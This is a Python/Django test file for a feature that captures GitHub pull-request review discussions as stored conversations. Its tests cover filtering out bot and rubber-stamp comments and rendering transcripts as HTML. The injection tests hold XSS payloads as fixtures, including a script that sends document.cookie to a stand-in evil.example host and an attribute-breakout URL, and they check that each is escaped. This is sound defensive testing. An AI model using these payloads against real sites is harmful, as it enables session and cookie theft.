"""Tests for capturing a merged PR's review discussion as a Conversation.

The filter is the feature. Capturing every merged PR would bury the handful
that contain real reasoning under a pile of "LGTM" on dependency bumps, and a
memory nobody trusts to be signal is one nobody searches. So most of these
tests are about what is *not* captured.
"""

from unittest.mock import patch

from django.test import TestCase

from apps.conversations.models import Conversation
from apps.integrations.github_app_models import GitHubAppInstallation, GitHubRepo
from apps.integrations.github_pr_capture import (
    MIN_SUBSTANTIVE_COMMENTS,
    _MAX_CONTENT_CHARS,
    _build_transcript,
    _is_bot,
    _is_substantive,
    maybe_capture_pr_discussion,
)
from apps.organizations.models import Organization, User


class _Resp:
    def __init__(self, payload):
        self._payload = payload
        self.ok = True
        self.status_code = 200

    def json(self):
        return self._payload


def _human(login, body, path="", when="2026-08-05T09:00:00Z"):
    return {"user": {"login": login, "type": "User"}, "body": body,
            "path": path, "created_at": when}


class CommentFilterTests(TestCase):
    def test_bots_are_recognised(self):
        self.assertTrue(_is_bot({"login": "dependabot[bot]", "type": "Bot"}))
        self.assertTrue(_is_bot({"login": "vercel[bot]", "type": "User"}))
        self.assertTrue(_is_bot({"login": "knoledgr[bot]", "type": "Bot"}))
        self.assertFalse(_is_bot({"login": "davitacols", "type": "User"}))

    def test_rubber_stamps_are_not_substantive(self):
        for stamp in ("LGTM", "lgtm!", "ship it", "+1", "👍", "Thanks!", "done"):
            self.assertFalse(_is_substantive(stamp), f"{stamp!r} should not count")

    def test_short_comments_are_not_substantive(self):
        self.assertFalse(_is_substantive("looks fine to me"))
        self.assertFalse(_is_substantive(""))

    def test_reasoning_is_substantive(self):
        self.assertTrue(_is_substantive(
            "I'd rather not add another dependency here — we already pull in "
            "two HTTP clients and this makes a third."
        ))

    def test_comment_starting_with_lgtm_but_explaining_still_counts(self):
        """Matching a prefix would drop real reasoning; match the whole comment."""
        self.assertTrue(_is_substantive(
            "LGTM, though I think we should revisit the retry budget later — "
            "three retries against a 30s timeout is 90 seconds of hanging."
        ))


class CaptureTests(TestCase):
    def setUp(self):
        self.org = Organization.objects.create(name="Capture QA", slug="capture-qa")
        self.user = User.objects.create_user(
            username="capture_user", email="capture@example.com", password="pass1234",
            organization=self.org, role="admin",
        )
        self.installation = GitHubAppInstallation.objects.create(
            organization=self.org, installation_id=880001, account_id=1,
            account_login="acme", installed_by=self.user,
        )
        self.repo = GitHubRepo.objects.create(
            organization=self.org, installation=self.installation, repo_id=77,
            full_name="acme/widgets", owner_login="acme", name="widgets",
        )
        self.pr = {
            "number": 12, "title": "Replace the retry loop",
            "html_url": "https://github.com/acme/widgets/pull/12",
            "body": "Swaps the hand-rolled loop for tenacity.",
            "merged": True, "merged_at": "2026-08-05T09:30:00Z",
        }

    def _capture_with(self, reviews=(), diff=(), comments=()):
        def fake_get(path, installation_id=None, params=None):
            if path.endswith("/reviews"):
                return _Resp(list(reviews))
            if "/pulls/" in path and path.endswith("/comments"):
                return _Resp(list(diff))
            return _Resp(list(comments))

        with patch("apps.integrations.github_pr_capture.github_get", side_effect=fake_get):
            return maybe_capture_pr_discussion(
                installation=self.installation, repo=self.repo, pr=self.pr
            )

    # -- the case worth capturing ------------------------------------------

    def test_real_argument_is_captured(self):
        conversation = self._capture_with(comments=[
            _human("alice",
                   "I'd rather not add another dependency here — we already pull "
                   "in two HTTP clients and this would make a third."),
            _human("bob",
                   "Fair, but the hand-rolled loop has no jitter, so every client "
                   "retries in lockstep and we hammer the service on recovery."),
            _human("alice",
                   "That's a good reason. Let's take tenacity and drop our own "
                   "backoff helper entirely."),
        ])

        self.assertIsNotNone(conversation)
        self.assertEqual(conversation.organization_id, self.org.id)
        self.assertEqual(conversation.source, Conversation.SOURCE_GITHUB_PR)
        self.assertEqual(conversation.external_id, "77:12")
        self.assertEqual(conversation.source_url, self.pr["html_url"])
        self.assertIn("PR #12", conversation.title)
        self.assertIn("jitter", conversation.content)
        self.assertIn("@alice", conversation.content)

    def test_capture_is_idempotent(self):
        """GitHub re-delivers webhooks; a second delivery must not duplicate."""
        thread = [
            _human("alice",
                   "I'd rather not add another dependency here — we already pull "
                   "in two HTTP clients and this would make a third, all with "
                   "their own timeout semantics."),
            _human("bob",
                   "Fair, but the hand-rolled loop has no jitter, so every client "
                   "retries in lockstep and we hammer the service exactly when "
                   "it is trying to recover."),
        ]
        first = self._capture_with(comments=list(thread))
        self.assertIsNotNone(first)

        second = self._capture_with(comments=list(thread))
        self.assertIsNone(second)
        self.assertEqual(
            Conversation.objects.filter(external_id="77:12").count(), 1
        )

    # -- the cases that must stay silent -----------------------------------

    def test_rubber_stamped_pr_is_not_captured(self):
        self.assertIsNone(self._capture_with(comments=[
            _human("alice", "LGTM"), _human("bob", "ship it"),
        ]))
        self.assertEqual(Conversation.objects.count(), 0)

    def test_bot_only_discussion_is_not_captured(self):
        """A dependabot PR with a Vercel preview is not institutional memory."""
        self.assertIsNone(self._capture_with(comments=[
            {"user": {"login": "dependabot[bot]", "type": "Bot"},
             "body": "Bumps pillow from 10.0.1 to 10.2.0. " * 12,
             "path": "", "created_at": "2026-08-05T09:00:00Z"},
            {"user": {"login": "vercel[bot]", "type": "Bot"},
             "body": "The latest updates on your projects. " * 12,
             "path": "", "created_at": "2026-08-05T09:01:00Z"},
        ]))
        self.assertEqual(Conversation.objects.count(), 0)

    def test_single_substantive_comment_is_not_enough(self):
        """One person explaining themselves is a note, not a discussion."""
        self.assertIsNone(self._capture_with(comments=[
            _human("alice",
                   "Swapping this out because the hand-rolled backoff has no "
                   "jitter and clients retry in lockstep on recovery."),
        ]))
        self.assertEqual(Conversation.objects.count(), 0)
        self.assertGreater(MIN_SUBSTANTIVE_COMMENTS, 1)

    def test_empty_discussion_is_not_captured(self):
        self.assertIsNone(self._capture_with())
        self.assertEqual(Conversation.objects.count(), 0)

    def test_one_failing_endpoint_does_not_lose_the_rest(self):
        def fake_get(path, installation_id=None, params=None):
            if path.endswith("/reviews"):
                raise RuntimeError("GitHub is having a moment")
            if "/pulls/" in path and path.endswith("/comments"):
                return _Resp([])
            return _Resp([
                _human("alice",
                       "I'd rather not add another dependency here — we already "
                       "pull in two HTTP clients and this would make a third, "
                       "each with its own timeout semantics."),
                _human("bob",
                       "Fair, but the hand-rolled loop has no jitter, so every "
                       "client retries in lockstep and we hammer the service "
                       "exactly when it is trying to recover."),
            ])

        with patch("apps.integrations.github_pr_capture.github_get", side_effect=fake_get):
            conversation = maybe_capture_pr_discussion(
                installation=self.installation, repo=self.repo, pr=self.pr
            )
        self.assertIsNotNone(conversation)

    # -- transcript ---------------------------------------------------------

    def test_transcript_attributes_each_speaker_and_keeps_the_link(self):
        transcript = _build_transcript(self.pr, [
            _human("alice", "First point about retries.", path="client.py"),
            _human("bob", "Second point about jitter."),
        ])
        self.assertIn("https://github.com/acme/widgets/pull/12", transcript)
        self.assertIn(">View full PR on GitHub</a>", transcript)
        self.assertIn("<strong>@alice</strong> on <code>client.py</code>:", transcript)
        self.assertIn("<strong>@bob</strong>:", transcript)
        self.assertIn("<blockquote><p>First point about retries.</p>\n</blockquote>", transcript)

    def test_transcript_preserves_line_breaks(self):
        """Content is rendered as HTML, where raw newlines collapse to nothing."""
        transcript = _build_transcript(self.pr, [
            _human("alice", "First line.\nSecond line."),
        ])
        self.assertRegex(transcript, r"<p>First line\.<br\s*/?>\s*Second line\.</p>")

    def test_transcript_renders_github_markdown_in_descriptions_and_reviews(self):
        pr = dict(self.pr, body=(
            "## Ledger totals\n\n"
            "| View | Amount |\n"
            "| --- | --- |\n"
            "| Owner Desk | **₦85,000** |\n\n"
            "Verify with `npm test`."
        ))
        transcript = _build_transcript(pr, [
            _human("alice", "1. Confirm the ledger.\n2. Run the checks.\n\n```js\nconst total = 0;\n```"),
        ])
        self.assertIn("<h2>Ledger totals</h2>", transcript)
        self.assertIn("<table>", transcript)
        self.assertIn("<td><strong>₦85,000</strong></td>", transcript)
        self.assertIn("<code>npm test</code>", transcript)
        self.assertIn("<ol>\n<li>Confirm the ledger.</li>", transcript)
        self.assertIn('<pre><code class="language-js">const total = 0;', transcript)

    def test_long_description_keeps_the_merge_summary_and_stops_before_a_large_section(self):
        pr = dict(self.pr, body=(
            "## Original approach\n\n" + "The order card reads the verified payment ledger. " * 55 +
            "\n\n## Merge summary\n\nAll 100 tests passed.\n\n"
            "## Long appendix\n\n" + "Detail. " * 1200
        ))
        transcript = _build_transcript(pr, [
            _human("alice", "I verified the numbers shown in the Owner Desk."),
        ])
        self.assertIn("<h2>Merge summary</h2>", transcript)
        self.assertIn("All 100 tests passed.", transcript)
        self.assertNotIn("Long appendix", transcript)
        self.assertIn("I verified the numbers", transcript)
        self.assertIn("This capture was shortened.", transcript)

    def test_transcript_limit_keeps_complete_review_blocks(self):
        transcript = _build_transcript(self.pr, [
            _human("alice", "The first review note stays readable."),
            _human("bob", "This complete paragraph fits.\n\n```text\n" + "Detail. " * 3000 + "\n```"),
            _human("charlie", "A later review appears on GitHub."),
        ])
        self.assertLessEqual(len(transcript), _MAX_CONTENT_CHARS)
        self.assertIn("This complete paragraph fits.</p>\n</blockquote>", transcript)
        self.assertNotIn("<pre>", transcript)
        self.assertNotIn("@charlie", transcript)
        self.assertTrue(transcript.endswith("View full PR on GitHub</a></p>"))

    # -- injection ----------------------------------------------------------

    def test_comment_markup_is_escaped(self):
        """The renderer uses dangerouslySetInnerHTML, so this is the real defence.

        A PR comment is written by anyone who can comment on a connected repo —
        on a public repository, anyone at all. Stored unescaped, markup here
        would execute in the browser of every colleague who opened the record.
        """
        transcript = _build_transcript(self.pr, [
            _human("mallory", '<img src=x onerror="alert(1)">'),
            _human("mallory", "<script>fetch('//evil.example/'+document.cookie)</script>"),
        ])
        # The property that matters is that nothing opens a tag. "onerror=" is
        # allowed to survive as literal text — inside an escaped &lt;img&gt; it
        # is inert prose, and asserting on it would be testing the payload
        # rather than the defence.
        self.assertNotIn("<img", transcript)
        self.assertNotIn("<script", transcript)
        self.assertIn("&lt;img", transcript)
        self.assertIn("&lt;script", transcript)
        self.assertNotIn('onerror="alert(1)"', transcript)

    def test_hostile_login_and_path_are_escaped(self):
        transcript = _build_transcript(self.pr, [
            {"user": {"login": "<script>x</script>", "type": "User"},
             "body": "A comment long enough to clear the substance threshold here.",
             "path": "<img src=x>", "created_at": "2026-08-05T09:00:00Z"},
        ])
        self.assertNotIn("<script>x", transcript)
        self.assertNotIn("<img src=x>", transcript)

    def test_hostile_pr_url_cannot_break_out_of_the_attribute(self):
        pr = dict(self.pr, html_url='https://x.test/"><script>alert(1)</script>')
        transcript = _build_transcript(pr, [
            _human("alice", "A comment long enough to clear the substance threshold."),
        ])
        self.assertNotIn("<script>alert(1)</script>", transcript)
        self.assertIn("&quot;", transcript)

    def test_pr_url_requires_http_or_https(self):
        transcript = _build_transcript(dict(self.pr, html_url="file:///example.txt"), [])
        self.assertNotIn("<a ", transcript)
